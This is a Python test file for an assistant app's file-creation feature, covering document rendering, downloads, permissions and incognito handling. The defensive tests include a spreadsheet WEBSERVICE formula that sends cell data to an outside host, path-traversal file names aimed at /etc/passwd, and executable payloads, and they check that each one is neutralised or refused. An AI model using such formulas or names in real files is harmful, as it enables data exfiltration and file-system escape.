"""Fichiers créés par Aira : fabrication, envoi dans la conversation, téléchargement et effacement."""

import base64
import importlib.util
import io
import json
import zipfile

import pytest
from docx import Document as Word
from openpyxl import load_workbook

from app.documents.extract import extract
from app.documents.render import RenderError, clean_name, render
from app.documents.slides import Presentation
from app.services.chat import MAX_ROUNDS
from tests.conftest import event
from tests.test_chat_privacy import SECRET, everything_stored
from tests.upstream import PNG, Reply

MARKDOWN = """# Rapport d'été

Un **texte** avec du `code` et un [lien](https://exemple.fr) → œ € 🎉

- premier
  - second

| Mois | Ventes |
|---|---|
| Juin | 1 200 |

## Suite

> Citation

1. Étape
"""


def text_of(name, data):
    return "\n".join(s.text for s in extract(name, data)[1])


@pytest.mark.parametrize("ext", ["pdf", "docx", "pptx"])
def test_markdown_becomes_a_readable_document(ext):
    data = render(f"r.{ext}", MARKDOWN)
    text = text_of(f"r.{ext}", data)
    for expected in ("Rapport d'été", "premier", "second", "Juin", "1 200", "Suite", "https://exemple.fr", "€"):
        assert expected in text
    assert "**" not in text and "|---" not in text


def test_word_and_slides_keep_their_structure():
    word = Word(io.BytesIO(render("r.docx", MARKDOWN)))
    assert [p.style.name for p in word.paragraphs if p.style.name.startswith("Heading")] == ["Heading 1", "Heading 2"]
    slides = Presentation(io.BytesIO(render("r.pptx", MARKDOWN))).slides
    assert [s.shapes.title.text_frame.text for s in slides] == ["Rapport d'été", "Rapport d'été (suite)", "Suite"]


def test_slides_and_pdf_work_without_pillow():
    """Pillow n'est pas installé : une présentation illustrée doit rester lisible."""
    from pptx.opc.constants import RELATIONSHIP_TYPE
    from pptx.opc.packuri import PackURI
    from pptx.parts.image import ImagePart

    assert importlib.util.find_spec("PIL") is None
    deck = Presentation(io.BytesIO(render("r.pptx", MARKDOWN)))
    slide = deck.slides[0]
    picture = ImagePart(PackURI("/ppt/media/image1.png"), "image/png", slide.part.package, PNG)
    slide.shapes._spTree.add_pic(99, "photo", "", slide.part.relate_to(picture, RELATIONSHIP_TYPE.IMAGE), 0, 0, 9, 9)
    deck.save(out := io.BytesIO())
    assert "image1.png" in str(zipfile.ZipFile(out).namelist())
    assert "Rapport d'été" in text_of("r.pptx", out.getvalue())


def test_spreadsheet_types_formulas_and_sheets():
    source = (
        "# Feuille: Budget\nPoste;Montant;Part;Date\nLoyer;850,50;45%;2026-01-05\nCode;007;1 200 €;\n"
        'Total;=SUM(B2:B3);=WEBSERVICE("http://x/"&B2);\n# Feuille: Autre\na,b\n1,2.5\n'
    )
    book = load_workbook(io.BytesIO(render("b.xlsx", source)))
    assert book.sheetnames == ["Budget", "Autre"]
    ws = book["Budget"]
    assert ws["B2"].value == 850.5 and ws["C2"].value == 0.45 and ws["D2"].value.year == 2026
    assert ws["B3"].value == "007" and ws["C3"].value == 1200
    assert ws["B4"].data_type == "f"
    # Une formule qui appelle l'extérieur reste du texte.
    assert ws["C4"].data_type == "s"
    assert [c.value for c in book["Autre"][2]] == [1, 2.5]


def test_archive_binary_and_text():
    data = render("p.zip", files=[{"name": "../../src/a.py", "content": "print(1)"}, {"name": "r.pdf", "content": "# T"}])
    with zipfile.ZipFile(io.BytesIO(data)) as z:
        assert z.namelist() == ["src/a.py", "r.pdf"] and z.read("r.pdf").startswith(b"%PDF")
    assert render("x.bin", base64.b64encode(b"\x00\x01").decode(), encoding="base64") == b"\x00\x01"
    assert render("t.csv", "é;1") == b"\xef\xbb\xbf\xc3\xa9;1"


@pytest.mark.parametrize(
    ("name", "content", "encoding"),
    [
        ("virus.exe", "x", "text"),
        ("a.bin", base64.b64encode(b"MZ....").decode(), "base64"),
        ("a.png", "pas une image", "text"),
        ("a.bin", "%%%", "base64"),
        ("a.txt", "", "text"),
    ],
)
def test_refused_files(name, content, encoding):
    with pytest.raises(RenderError):
        render(name, content, encoding=encoding)


def test_names_cannot_escape():
    assert clean_name("../../etc/pa:ss\nwd.txt") == "passwd.txt"
    with pytest.raises(RenderError):
        clean_name("sans extension")


def create(name="rapport.pdf", content=MARKDOWN, text=""):
    return Reply(text, tools=[("file_create", {"name": name, "content": content})], cost=0.002)


async def test_file_is_attached_downloadable_and_editable(registry, alice, bob, upstream, settings, tmp_path):
    settings(data_dir=tmp_path)
    c = await alice.conversation()
    upstream.queue(create(), Reply("Voici ton rapport.", cost=0.001))
    events = await alice.say(c["id"], "Crée-moi un rapport en PDF")
    sent, done = event(events, "file"), event(events, "done")
    assert sent["name"] == "rapport.pdf" and sent["kind"] == "pdf" and "data_b64" not in sent
    assert done["meta"]["cost_usd"] == pytest.approx(0.003) and done["meta"]["cost_status"] == "confirmed"
    message = (await alice.get(f"/api/v1/conversations/{c['id']}")).json()["messages"][1]
    assert message["content"] == "Voici ton rapport." and message["attachments"][0]["id"] == sent["id"]

    url = f"/api/v1/documents/{sent['id']}/file"
    r = await alice.get(url)
    assert r.content.startswith(b"%PDF") and r.headers["content-type"] == "application/octet-stream"
    assert "attachment" in r.headers["content-disposition"]
    assert (await bob.get(url)).status_code == 404

    # Son texte source repart au modèle, pour pouvoir le modifier.
    await alice.say(c["id"], "Change le titre")
    assert "Rapport d'été" in upstream.chats[-1][1]["messages"][0]["content"]
    # Refaire une réponse retire le fichier qu'elle avait produit.
    upstream.queue(create("v1.txt", "un"), Reply("Fait."))
    first = event(await alice.say(c["id"], "Fais un fichier texte"), "file")
    upstream.queue(create("v2.txt", "deux"), Reply("Refait."))
    await alice.say(c["id"], "x", retry=True)
    assert (await alice.get(f"/api/v1/documents/{first['id']}/file")).status_code == 404

    assert (await alice.delete(f"/api/v1/conversations/{c['id']}")).status_code == 204
    assert not [p for p in tmp_path.rglob("*") if p.is_file()]


async def test_page_is_reread_whole_and_only_in_its_last_version(registry, alice, upstream):
    c = await alice.conversation()
    body = "\n\n".join(f"<p>ligne {i}</p>" for i in range(2000))
    upstream.queue(create("jeu.html", f"<h1>UN</h1>{body}"), Reply("Voilà."))
    events = await alice.say(c["id"], "Montre-moi un POC de jeu")
    assert "building" in [e for e, _ in events] and event(events, "file")["name"] == "jeu.html"
    upstream.queue(create("jeu.html", f"<h1>DEUX</h1>{body}"), Reply("Voilà."))
    await alice.say(c["id"], "Change le titre")
    assert body in upstream.chats[-2][1]["messages"][0]["content"]
    await alice.say(c["id"], "Merci")
    system = upstream.chats[-1][1]["messages"][0]["content"]
    assert "<h1>DEUX</h1>" in system and "<h1>UN</h1>" not in system


async def test_imported_documents_are_not_downloadable(alice):
    d = (await alice.post("/api/v1/documents", content=b"bonjour", headers={"X-File-Name": "a.txt"})).json()
    assert d["stored"] is False
    assert (await alice.get(f"/api/v1/documents/{d['id']}/file")).status_code == 404


async def test_invalid_file_is_reported_to_the_model(registry, alice, upstream):
    c = await alice.conversation()
    upstream.queue(create("virus.exe", "x"), Reply("Impossible."))
    events = await alice.say(c["id"], "Crée un fichier")
    assert not [e for e, _ in events if e == "file"]
    assert "exécutables" in upstream.chats[-1][1]["messages"][-1]["content"]


async def test_file_loop_is_bounded(registry, alice, upstream):
    c = await alice.conversation()
    upstream.default = create("a.txt", "x")
    events = await alice.say(c["id"], "Crée un fichier")
    assert events[-1][0] == "done" and len(upstream.chats) == MAX_ROUNDS


async def test_file_request_needs_a_capable_model_but_respects_a_forced_one(registry, alice, upstream):
    c = await alice.conversation(strategy="economy")
    assert "sans/outils" not in event(await alice.say(c["id"], "Génère un fichier Excel"), "routing")["model"]
    c = await alice.conversation(forced_model="openrouter:sans/outils")
    events = await alice.say(c["id"], "Génère un fichier Excel")
    assert events[-1][0] == "done" and "tools" not in upstream.chats[-1][1]


async def test_denied_tool_is_not_offered(registry, alice, upstream):
    r = await alice.put("/api/v1/tools/file_create/permission", json={"policy": "deny"})
    assert r.status_code < 300, r.text
    c = await alice.conversation()
    upstream.queue(create(), Reply("Je ne peux pas."))
    events = await alice.say(c["id"], "Crée un PDF")
    assert not [e for e, _ in events if e == "file"] and "file_create" not in str(upstream.chats[0][1].get("tools"))


async def test_incognito_file_goes_to_the_device_only(registry, alice, upstream, settings, tmp_path):
    settings(data_dir=tmp_path)
    upstream.queue(create("note.txt", SECRET), Reply("Voilà."))
    events = await alice.stream_events("/api/v1/incognito/messages", {"content": "Crée un fichier texte"})
    assert base64.b64decode(event(events, "file")["data_b64"]).decode() == SECRET
    assert SECRET not in await everything_stored() and SECRET not in json.dumps(event(events, "done"))
    assert not [p for p in tmp_path.rglob("*") if p.is_file()]
